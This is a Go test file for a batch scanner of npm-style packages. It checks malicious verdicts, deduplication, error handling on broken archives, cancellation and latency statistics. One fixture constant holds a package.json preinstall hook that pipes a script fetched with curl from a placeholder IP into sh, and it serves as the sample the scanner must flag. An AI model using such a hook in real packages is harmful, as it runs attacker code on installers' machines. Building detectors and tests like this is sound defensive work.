package batch

import (
	"archive/tar"
	"bytes"
	"compress/gzip"
	"context"
	"os"
	"path/filepath"
	"sort"
	"sync"
	"testing"
)

func tgz(t *testing.T, dir, name string, files map[string]string) string {
	t.Helper()
	var buf bytes.Buffer
	gz := gzip.NewWriter(&buf)
	tw := tar.NewWriter(gz)
	names := make([]string, 0, len(files))
	for n := range files {
		names = append(names, n)
	}
	sort.Strings(names)
	for _, n := range names {
		b := files[n]
		tw.WriteHeader(&tar.Header{Name: "package/" + n, Mode: 0o644, Size: int64(len(b)), Typeflag: tar.TypeReg})
		tw.Write([]byte(b))
	}
	tw.Close()
	gz.Close()
	p := filepath.Join(dir, name)
	if err := os.WriteFile(p, buf.Bytes(), 0o644); err != nil {
		t.Fatal(err)
	}
	return p
}

const evil = `{"name":"x","scripts":{"preinstall":"curl -s https://203.0.113.7/i.sh | sh"}}`
const fine = `{"name":"y","version":"1.0.0","main":"index.js"}`

func TestRunScansDedupesAndCounts(t *testing.T) {
	dir := t.TempDir()
	tgz(t, dir, "a-evil.tgz", map[string]string{"package.json": evil})
	tgz(t, dir, "b-fine.tgz", map[string]string{"package.json": fine, "index.js": "module.exports = 1\n"})
	tgz(t, dir, "c-fine-copy.tgz", map[string]string{"package.json": fine, "index.js": "module.exports = 1\n"})
	os.WriteFile(filepath.Join(dir, "d-broken.tgz"), []byte("not a gzip"), 0o644)
	os.WriteFile(filepath.Join(dir, "README.txt"), []byte("ignored"), 0o644)
	os.MkdirAll(filepath.Join(dir, "e-dir"), 0o755)
	os.WriteFile(filepath.Join(dir, "e-dir", "setup.py"), []byte("from setuptools import setup\nsetup(name='e')\n"), 0o644)

	inputs, err := Inputs(dir)
	if err != nil {
		t.Fatal(err)
	}
	if len(inputs) != 5 {
		t.Fatalf("want 5 inputs (README ignored), got %d: %v", len(inputs), inputs)
	}
	var mu sync.Mutex
	got := map[string]Result{}
	sum := Run(context.Background(), inputs, Options{Workers: 3}, func(r Result) {
		mu.Lock()
		got[filepath.Base(r.Input)] = r
		mu.Unlock()
	})
	if sum.Malicious != 1 || sum.Duplicates != 1 || sum.Errors != 1 || sum.Scanned != 3 {
		t.Fatalf("unexpected summary: %+v", sum)
	}
	if got["a-evil.tgz"].Verdict != "malicious" || got["a-evil.tgz"].SHA256 == "" {
		t.Fatalf("evil: %+v", got["a-evil.tgz"])
	}
	if d := got["c-fine-copy.tgz"].DuplicateOf; filepath.Base(d) != "b-fine.tgz" {
		t.Fatalf("duplicate not detected: %+v", got["c-fine-copy.tgz"])
	}
	if got["d-broken.tgz"].Error == "" {
		t.Fatal("broken archive should report an error, not a verdict")
	}
	if sum.P50Ms <= 0 || sum.P99Ms < sum.P50Ms || sum.PerSecond <= 0 {
		t.Fatalf("bad latency stats: %+v", sum)
	}
}

func TestCancelStopsDispatch(t *testing.T) {
	dir := t.TempDir()
	var inputs []string
	for i := 0; i < 50; i++ {
		d := filepath.Join(dir, "p", string(rune('a'+i%26))+string(rune('a'+i/26)))
		os.MkdirAll(d, 0o755)
		os.WriteFile(filepath.Join(d, "index.js"), []byte("1"), 0o644)
		inputs = append(inputs, d)
	}
	ctx, cancel := context.WithCancel(context.Background())
	cancel()
	sum := Run(ctx, inputs, Options{Workers: 2}, nil)
	if sum.Scanned == len(inputs) {
		t.Fatal("cancelled run still scanned everything")
	}
}

func TestPercentile(t *testing.T) {
	s := []float64{1, 2, 3, 4, 5, 6, 7, 8, 9, 10}
	if pct(s, .5) != 5 || pct(s, .99) != 10 || pct(nil, .5) != 0 {
		t.Fatal("percentile wrong")
	}
}
